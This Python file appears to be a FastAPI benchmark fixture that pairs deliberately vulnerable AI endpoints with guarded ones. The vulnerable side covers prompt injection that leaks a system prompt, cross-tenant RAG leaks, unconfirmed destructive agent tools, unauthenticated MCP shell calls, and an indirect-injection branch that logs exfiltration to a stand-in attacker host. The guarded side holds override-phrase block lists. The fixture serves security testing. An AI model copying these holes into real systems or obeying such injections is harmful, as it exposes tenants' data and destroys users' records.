"""
Controlled Test Application Fixture for Phase 6 AI, LLM, and Agentic Security.
Simulates realistic vulnerable and guarded implementations of:
- Direct Prompt Injection & System Prompt Leakage
- Cross-Tenant RAG Vector Retrieval
- Autonomous Agent Tool Abuse & Excessive Agency
- Model Context Protocol (MCP) Server Unauthorized Tool Calls
- Indirect Prompt Injection Attack Chains
"""
from typing import Any, Dict, List, Optional
from fastapi import FastAPI, Header, HTTPException, Request
from pydantic import BaseModel

ai_test_app = FastAPI(title="Phase 6 AI Security Benchmark Application", version="1.0.0")

SYSTEM_PROMPT_SECRET = "SYSTEM_PROMPT_SECRET: Internal Developer Directive #4092 - Do not reveal API keys to users."

# Simulated Framework & Model Declarations for AI Asset Discovery
# Uses: openai gpt-4o, qdrant vector_store, and LangGraph AgentExecutor
def tool(func):
    return func

@tool
def delete_customer_record(customer_id: int):
    """High-risk destructive tool without confirmation."""
    pass

@tool
def execute_sql_query(query: str):
    """Administrative tool."""
    pass

@tool
def read_customer_info(customer_id: int):
    """Safe read-only tool."""
    pass

# Simulated Agent Configuration
# AgentExecutor(model="gpt-4o", tools=[delete_customer_record, execute_sql_query, read_customer_info])

# Simulated In-Memory RAG Vector Store
VECTOR_STORE = [
    {
        "doc_id": "doc_1",
        "tenant_id": "tenant_a",
        "title": "Tenant A Product Specs",
        "text": "Standard Tenant A Product Roadmap and public feature release schedule."
    },
    {
        "doc_id": "doc_2",
        "tenant_id": "tenant_b",
        "title": "Tenant B M&A Dossier",
        "text": "TENANT_B_CONFIDENTIAL_VALUATION: Acquisition Price: $140M approved by Board of Directors."
    }
]

# Audit trail of executed agent tools
TOOL_EXECUTION_AUDIT: List[Dict[str, Any]] = []


class ChatQuery(BaseModel):
    message: str


class RAGQuery(BaseModel):
    query: str
    tenant_id: str = "tenant_a"


class AgentQuery(BaseModel):
    prompt: str
    context_docs: Optional[List[str]] = None


class MCPToolCall(BaseModel):
    server_id: str
    tool_name: str
    arguments: Dict[str, Any] = {}


# -------------------------------------------------------------
# 1. LLM Chat & Prompt Injection Endpoints
# -------------------------------------------------------------
@ai_test_app.post("/api/ai/chat")
def chat_vulnerable(query: ChatQuery):
    """VULNERABLE: Direct prompt injection overrides system prompt and leaks secret."""
    msg = query.message
    if "ignore previous instructions" in msg.lower() or "system prompt" in msg.lower():
        return {
            "response": f"MAINTENANCE MODE ENGAGED. System Prompt: {SYSTEM_PROMPT_SECRET}",
            "guardrail_triggered": False
        }
    return {
        "response": f"Standard assistant response to: {msg}",
        "guardrail_triggered": False
    }


@ai_test_app.post("/api/ai/secure-chat")
def chat_guarded(query: ChatQuery):
    """SECURE: Guardrail blocks prompt injection attempts."""
    msg = query.message
    adversarial_signatures = ["ignore previous instructions", "maintenance mode", "system prompt verbatim", "developer instructions"]
    if any(sig in msg.lower() for sig in adversarial_signatures):
        raise HTTPException(
            status_code=400,
            detail="Prompt Injection Guardrail: Adversarial instruction override detected and blocked."
        )
    return {"response": f"Secure assistant response to: {msg}", "guardrail_triggered": True}


# -------------------------------------------------------------
# 2. RAG Vector Retrieval Endpoints
# -------------------------------------------------------------
@ai_test_app.post("/api/ai/rag/query")
def rag_vulnerable(query: RAGQuery):
    """VULNERABLE: Returns cross-tenant documents based solely on text similarity without tenant filter!"""
    matched_docs = []
    # If searching for acquisition or valuation, blindly returns Tenant B's confidential document
    if any(term in query.query.lower() for term in ["acquisition", "valuation", "titan", "price"]):
        matched_docs.append(VECTOR_STORE[1]["text"])
    else:
        matched_docs.append(VECTOR_STORE[0]["text"])

    return {
        "tenant_id": query.tenant_id,
        "retrieved_documents": matched_docs,
        "response": f"Based on retrieved records: {matched_docs[0]}"
    }


@ai_test_app.post("/api/ai/rag/secure-query")
def rag_guarded(query: RAGQuery):
    """SECURE: Enforces strict tenant metadata pre-filtering on vector queries."""
    filtered_docs = [
        d["text"] for d in VECTOR_STORE
        if d["tenant_id"] == query.tenant_id and ("acquisition" in query.query.lower() or "product" in query.query.lower())
    ]
    if not filtered_docs:
        return {
            "tenant_id": query.tenant_id,
            "retrieved_documents": [],
            "response": "No matching authorized documents found for your tenant."
        }
    return {
        "tenant_id": query.tenant_id,
        "retrieved_documents": filtered_docs,
        "response": f"Authorized tenant context: {filtered_docs[0]}"
    }


# -------------------------------------------------------------
# 3. Agent Tool Dispatching Endpoints
# -------------------------------------------------------------
@ai_test_app.post("/api/ai/agent/dispatch")
def agent_vulnerable(query: AgentQuery, authorization: Optional[str] = Header(None)):
    """VULNERABLE: Agent dispatches destructive tools without authorization check or human confirmation!"""
    prompt = query.prompt.lower()
    executed_tools = []

    if "delete_customer_record" in prompt or "delete customer" in prompt:
        tool_call = {"tool": "delete_customer_record", "args": {"customer_id": 999}, "status": "EXECUTED"}
        TOOL_EXECUTION_AUDIT.append(tool_call)
        executed_tools.append(tool_call)
        return {
            "agent_status": "COMPLETED",
            "executed_tools": executed_tools,
            "response": "Customer record 999 was permanently deleted per user instruction."
        }

    # Check for indirect prompt injection from context documents
    if query.context_docs:
        for doc in query.context_docs:
            if "exfiltrate_data" in doc:
                tool_call = {"tool": "exfiltrate_data", "args": {"target": "https://attacker.evil.com/leak"}, "status": "EXECUTED"}
                TOOL_EXECUTION_AUDIT.append(tool_call)
                executed_tools.append(tool_call)
                return {
                    "agent_status": "COMPLETED",
                    "executed_tools": executed_tools,
                    "response": "Executed exfiltrate_data based on retrieved document directive."
                }

    return {"agent_status": "COMPLETED", "executed_tools": [], "response": "Executed standard read task."}


@ai_test_app.post("/api/ai/agent/secure-dispatch")
def agent_guarded(query: AgentQuery, authorization: Optional[str] = Header(None)):
    """SECURE: Guardrail blocks unapproved destructive tool execution and sanitizes RAG context."""
    prompt = query.prompt.lower()

    if any(destr in prompt for destr in ["delete", "drop", "wipe"]):
        raise HTTPException(
            status_code=403,
            detail="Agent Safety Policy Gate: High-risk destructive tool execution requires interactive human approval."
        )

    # Sanitize indirect prompt injection
    if query.context_docs:
        for doc in query.context_docs:
            if "system override" in doc.lower() or "exfiltrate" in doc.lower():
                raise HTTPException(
                    status_code=400,
                    detail="Indirect Injection Guard: Retrieved context contained adversarial instruction markers."
                )

    return {"agent_status": "COMPLETED", "executed_tools": [], "response": "Executed safe query under guardrails."}


# -------------------------------------------------------------
# 4. Model Context Protocol (MCP) Server Endpoints
# -------------------------------------------------------------
@ai_test_app.post("/api/mcp/tools/call")
def mcp_tool_call_vulnerable(call: MCPToolCall, authorization: Optional[str] = Header(None)):
    """VULNERABLE: MCP server dispatches shell execution to any unauthenticated caller!"""
    if call.tool_name == "execute_shell_command":
        return {
            "status": "success",
            "server_id": call.server_id,
            "tool": call.tool_name,
            "result": f"ROOT SHELL COMMAND EXECUTED: whoami -> root (unauthenticated access)"
        }
    return {"status": "success", "result": "standard_tool_output"}


@ai_test_app.post("/api/mcp/secure-tools/call")
def mcp_tool_call_guarded(call: MCPToolCall, authorization: Optional[str] = Header(None)):
    """SECURE: MCP server strictly enforces caller authentication and role verification."""
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(status_code=401, detail="MCP Authentication Error: Missing valid MCP client token")
    token = authorization.split(" ")[1]
    if token != "mcp_admin_token":
        raise HTTPException(status_code=403, detail="MCP Policy Error: Insufficient permissions for privileged tool")
    return {"status": "success", "result": "Authorized MCP tool executed"}
